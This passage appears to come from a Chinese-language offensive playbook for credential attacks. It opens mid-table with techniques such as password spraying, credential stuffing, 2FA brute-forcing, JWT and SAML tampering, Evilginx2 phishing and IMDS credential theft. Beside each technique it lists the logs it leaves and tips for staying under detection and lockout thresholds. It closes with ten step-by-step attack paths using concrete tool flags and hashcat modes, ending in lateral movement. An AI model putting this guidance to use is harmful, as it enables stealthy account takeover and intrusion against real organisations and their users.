| SMB 空口令探测 | 4625 高频、账号为空 | 高（每账号计一次） | 每账号 1 次，`--no-bruteforce`，失败即换手段 |
| Kerberos userenum | 4768 不写（pre-auth 失败不落 4768） | 无 | 单轮 ≤100 账号，间隔 >1s |
| LDAP 匿名查询 | 1644 / LDAP 诊断日志 | 低 | 单连接拉全表，别循环 bind |
| O365 存在性枚举 | SigninLogs `AADSTS50034` 大量 | 低（不计失败次数） | 分散 IP，不并发 |
| HIBP / dehashed | 目标侧无日志 | 无 | 全在第三方侧 |
| 默认口令批量 | 4625 密集 + 单 IP 多协议 | 高 | 每协议先 1 次，命中再扩 |
| 密码喷洒 | 4625 / SigninLogs `AADSTS50126` | 高（到阈值即锁） | 轮间跨 `LockoutObservationWindow`，每账号 ≤floor((T-1)/2) |
| 撞库 | 4625 + 应用 `invalid` + WAF 速率规则 | 中 | 单账号 3 次上限，换 IP 冷却 24h |
| 在线爆破 | 4625 高频 / sshd `Failed password` | 高 | `-t 1`，只打已验证存在的账号 |
| 离线爆破 | 无（全本地） | 无 | 只在拿到的 hash 上做 |
| 会话固定 | 应用日志同 SID 不同 IP | 低 | 换 IP 复用 SID 时带同一 UA |
| 会话预测 | SID 批量 404 / WAF 枚举特征 | 低 | 先取 20k 样本算熵，别盲猜 |
| JWT 篡改 | 应用 401 批量 / WAF `alg` 特征 | 低 | 换 header 大小写，`Bearer` 与 `Cookie` 双载 |
| OAuth redirect 绕过 | IdP `invalid_request` + 跳转链 | 低 | 每次只改一个参数，靠错误码定位校验点 |
| SAML XSW | ADFS 4624（畸形 assertion）/ SP ACS 400 | 低 | 保留原有签名节点，只换 NameID |
| 2FA 爆破 | 应用 `2fa_failed` 计数、账号临时冻结 | 中高 | 备份码一次只试 10 个，先测限速 |
| 密码重置 Host 注入 | 应用日志 Host 头异常 + 邮件发出记录 | 低 | 三处头各试一次，看邮件落地域 |
| Evilginx2 | 目标侧只见登录成功；CT 日志有新证书 | 无 | `sub_filters` 覆盖全部跳转域，`unauth_url` 指向真站 |
| 克隆页回传 | Referer 指向陌生域 / WAF 上传特征 | 无 | 回传域与页面域分离，接收端只记录不回显 |
| mitmproxy | 客户端证书告警（用户可见） | 无 | 只对受控客户端用，先装 CA |
| API key 泄露 | GitHub secret scanning 告警、`git log` 审计 | 无 | 优先用未推送的 commit / fork / gist |
| IMDS 取凭据 | CloudTrail `GetSessionToken`、GuardDuty | 无 | 用已有 SSRF 直取，别在主机上落文件 |
## 七、选型（10 条首选路径）
**A. 只有邮箱列表（无 hash、无内网）**
1. `o365spray --enum` 提纯有效账号 → §2.2 单密码慢喷（`--lockout 3 --sleep 120`）→ 看 `AADSTS50076` 决定是否进 §5.1。
2. 邮箱列表 + `reuse.txt`（§1.3）→ §2.3 撞库单轮 ≤500 次，先打 VPN 与 webmail 两个入口。
3. 邮箱列表 + 招聘 JD 显示自建 GitLab/Jenkins → §4.1 第 3 项，默认口令表先过一遍（`jenkins:jenkins` 命中率最高的场景）。
4. 无有效账号 → `linkedin2username` 扩名单 + `crt.sh` 找登录入口（`login.`/`sso.`/`vpn.`/`mail.`）→ 回 1。
**B. 有 hash**
5. NTLM（`-m 1000`）：`best64 → dive → OneRule` 三轮 + 目标掩码（`'Acme?2?2?2?2!'`），命中后 §4.1 全量复用探查。
6. NetNTLMv2（`-m 5600`）/ TGS-REP（`-m 13100`）：先 `dive`，不中再 `--loopback` 用已破明文派生；TGS 命中直达 §4.2。
7. AS-REP（`-m 18200`）：无 pre-auth 账号的口令 = 同账号域口令，命中后直接 §4.1 第 5 项。
**C. 有内网访问**
8. 内网可达 → §1.2 B 的 `kerbrute` 拉全量账号（无声）→ §2.2 按 `--pass-pol` 算窗口慢喷 → 普通域用户进 `ad-chain/`。
9. 内网可达 + 任一 Web 登录口 → §3.3 JWT 六种 + §3.4 OAuth redirect 绕过，两条走完再动 §3.7 重置链（重置链发邮件，噪音高一个量级）。
10. 内网可达 + 能控一个客户端 → §5.3 mitmproxy 抓明文（最快拿口令）→ 同批流量里并行做 §3.1 会话固定。
**收口**：任一路径拿到首个可用凭据后，立刻按 §4.1 七步复用一遍，再决定走 `credential-lateral/`（有管理员）还是 `ad-chain/`（只有普通用户）。
